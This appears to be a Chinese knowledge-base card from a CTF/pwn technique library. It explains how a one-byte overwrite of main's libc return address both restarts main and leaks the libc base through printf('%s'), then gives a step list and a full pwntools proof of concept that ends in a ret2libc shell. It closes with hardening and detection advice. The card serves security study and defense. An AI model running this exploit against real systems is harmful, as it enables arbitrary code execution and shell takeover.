---
id: binary-pwn-stack-ret2main-onebyte-overwrite-printf-leak-libc
title: 单次 read 后一字节改写 main 返回地址：ret 抖回 main 重启，printf("%s") 越界输出被改返回地址直接泄 libc，再打 ret2libc
type: scenario
domain: binary
path: binary/pwn/stack
technique: ret2main-partial-overwrite-printf-string-leak-libc-ret2libc
tags:
- pwn
- stack
- ret2main
- partial-overwrite
- libc-leak
- printf-leak
- ret2libc
- pie
- rop
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1173
  verified_at: '2026-12-13T16:43:29+08:00'
  notes: 已对照原文全文19图核对：改写main返回地址低字节0x90为0x66重启main、printf %s越界泄libc_base+0x29d66、二轮ret2libc与原文exp一致；已删去原文未提的非预期解表述；未填affected_versions
url: /docs/binary/pwn/stack/binary-pwn-stack-ret2main-onebyte-overwrite-printf-leak-libc/
draft: false
kb_aliases:
- 一字节 ret2main 泄露 libc
- 改写返回地址低字节重启 main
- printf %s 泄漏返回地址
- 单次输入 ret2main 泄 libc
- __libc_start_main 返回地址低字节
- read 溢出后再 printf %s
---

## 一句话结论

当 64 位 PIE 程序只有一次 `read(0, buf, n)`（n 略大于缓冲区+8）且随后对同一缓冲区执行 `printf("%s", buf)` 时，可用 `'A'*0x108 + p8(low)` 只改写 main 保存的返回地址（位于 libc 启动链、低字节固定）的最低 1 字节：`printf` 的 `%s` 越过缓冲区把该返回地址当字符串输出，得到 libc 指针（打印值 = libc_base + 改写后落点偏移，本例 0x29d66）直接算出 libc 基址；函数返回时低字节又把执行流带回 main 入口附近，main 重启并给出第二轮 read，再用 `pop rdi; /bin/sh; ret; system` 完成 ret2libc。

## 原理

- **main 的返回地址天然在 libc 里**：`_start → __libc_start_main → __libc_start_call_main` 后，由 libc 中的调用序列（如 `call rax`，rax 提前装入 main 指针）调用 main；main 返回后回到该 call 的下一条指令。这个返回地址位于 libc 映射内，ASLR 只随机化高位，页内偏移（至少低 1 字节）固定。
- **一字节部分覆写即可改变落点**：main 本体在 PIE 二进制里（高位与 libc 返回地址不同），不能直接用 1 字节返回 main；但把 libc 内返回地址的最低字节改小（本例 0x90→0x66）可以落到同一调用序列中 main 入口/装载 main 指针的 gadget 上，从而重新执行 main。由于只改低字节、高字节不动，不需要预先知道 libc 基址或 PIE 基址。
- **同一趟载荷顺带泄 libc**：payload 前 0x108 字节填满 buf（0x100）与 saved rbp，第 265 字节落在返回地址最低字节。`printf("%s", buf)` 按 C 字符串从 buf 扫到 NUL，会把被改写的返回地址连同其高字节一起打印（x86-64 用户地址高两字节为 0，输出 6 字节后停止），因此打印值就是一个 libc 指针；它等于"改写后的落点偏移"（本例 0x29d66）加 libc_base，减去该常量即得 libc 基址。这一步不依赖 canary/PIE 泄露，也没有额外输出函数。
- **为什么必须一次 send 而不带换行**：返回地址占 0x108..0x10f，`sendline` 追加的 `\n` 会写进返回地址第 2 字节，破坏 libc 地址；第一趟必须用 `send(payload)` 精确写入 0x109 字节。（原文另一题也强调 `send` 与 `sendline` 对 canary 泄露的差别。）
- **第二轮**：main 重启后重新执行 init/read/printf，栈布局与第一次相同，第二轮按 `'A'*0x108 + pop_rdi + /bin/sh + ret + system` 覆盖返回地址；`ret` 仅用于 16 字节栈对齐，避免 system 内 movaps 崩溃。
- **成立前提**：返回地址确属 libc 启动链且低字节页内固定；目标 libc 附件可得，能确定"重启落点偏移"（本例 0x29d66）与 system/pop rdi/ret 偏移；程序在溢出后、返回前用 `%s`/`puts` 输出同一缓冲区（非定长 write）。

## 触发条件

- 64 位 PIE ELF，栈溢出可覆盖 saved rbp 与 main 的返回地址（read 长度 = 缓冲区 + 0x10 或更大），无 canary 或 canary 已通过其它方式泄露。
- 溢出后程序对同一缓冲区执行 `printf("%s", buf)`/`puts(buf)` 等字符串输出，且缓冲区内容不以 NUL 提前终止（填充用非零字节）。
- main 返回地址位于 libc 启动链（常规 glibc 动态链接程序满足），且目标 libc 与本地一致或有附件，可算出低字节落点。
- 程序在 main 重启后仍有第二次输入路径（同一 read 即满足）。
- 目标未强制 CET shadow stack（否则改写返回地址会触发控制流保护）。

## 利用步骤

1. checksec/反编译：确认 PIE、无 canary、`read` 长度大于缓冲区、随后 `printf("%s", buf)`；记录 buf 到返回地址的偏移（本例 0x108）。
2. gdb 在 main 返回处断点，观察返回地址（如 `__libc_start_main+0x80` 一类）与栈上 main 指针；对照 libc 附件，找到把执行流带回 main 的低字节值（本例把 0x90 改为 0x66，落点偏移 0x29d66）。
3. 第一轮：`io.send(b'A'*0x108 + p8(0x66))`（不要 sendline），接收 `%s` 输出，从输出尾部取 6 字节返回地址：`leak = u64(io.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))`，`libc_base = leak - 0x29d66`。
4. 计算 `system = libc_base + libc.sym['system']`、`binsh = libc_base + next(libc.search(b'/bin/sh'))`、`pop_rdi`/`ret` 偏移。
5. 第二轮（main 重启后）：`io.sendline(b'A'*0x108 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system))`，进入 shell。
6. 若重启落点偏移与本地不同：用 gdb 单步确认低字节对应的 gadget，或换多个低字节重试（落在 main 执行区间内即可）。

## PoC

```python
from pwn import *

context(arch='amd64', os='linux', log_level='debug')
io = remote('target', 0)
libc = ELF('./libc.so.6')

# 第一轮：一字节改写 main 返回地址低字节（0x90 -> 0x66），同时让 printf("%s") 带出该返回地址
io.send(b'A' * 0x108 + p8(0x66))          # 必须 send，不能 sendline（换行会覆盖返回地址第 2 字节）
leak = u64(io.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
libc_base = leak - 0x29d66                # 0x29d66 为本例 libc 中改写后落点的偏移，需按附件重算
log.info('libc_base: ' + hex(libc_base))

pop_rdi = libc_base + 0x2a3e5             # 偏移随 libc 版本变化
ret     = libc_base + 0x29139
system  = libc_base + libc.sym['system']
binsh   = libc_base + next(libc.search(b'/bin/sh'))

# 第二轮：main 重启后再次溢出，ret2libc（ret 用于 16 字节栈对齐）
io.sendline(b'A' * 0x108 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system))
io.interactive()
```

说明：原文用该流程成功获取 shell 与 flag；偏移、低字节与 libc 版本强相关，需按目标附件重算。未在本机复现。

## 变体与关联

- 关联：[[binary-pwn-stack-ret2main-libc-start-call-main-call-rax-partial-overwrite]] 只讲"低字节改写重启 main 以增加交互轮次"；本卡的可复用点是同一次部分覆写 + `%s` 越界输出把返回地址本身变成 libc 泄露，单趟完成"泄露 + 重启"。
- 关联：[[binary-pwn-stack-pie-base-leak-csu-init-return-address]] 是 `puts` 越界泄二进制内返回地址得 PIE 基址（变体明确提到可换成 main 返回地址/`__libc_start_main` 调用点）；本卡泄的是 libc 返回地址并直接回到 main。
- 变体：无 `printf("%s")` 时改用其它字符串输出（`puts`、`strlen`+`write`）同样能带出返回地址；若输出按定长 write，则需要其它泄露原语。
- 变体：重启落点也可选 `__libc_start_call_main` 内 `mov rax,[rsp]; call rax` 一类重装 main 指针的 gadget（见关联卡），区别只是低字节取值。
- 边界：静态链接/非 glibc/被拦截的 main 调用链不适用；有 canary 时需先泄露 canary；真 CET shadow stack 会使返回地址覆写直接崩溃。

## 检测与防御

- 编译加固：PIE + canary + Full RELRO 全开；`read` 长度严格等于缓冲区；输出改为 `printf("%.*s", len, buf)` 或 `write(1, buf, n)`，禁止对未终止缓冲区用 `%s`/`puts`。
- 运行防护：启用 CET shadow stack 可阻断返回地址改写类利用。
- 检测：同一连接内 main/init 被多次执行、输出长度远超缓冲区、输出中出现 6 字节 libc 指针后紧跟第二轮超长输入并出现 pop rdi/ret 形态的 ROP、进程随后执行 execve/system。
- 审计：搜索 `read(0, buf, N)`（N > sizeof(buf)）后紧跟 `printf("%s", buf)`/`puts(buf)` 的组合，是"泄露+重启"型单次输入题目的典型形态。
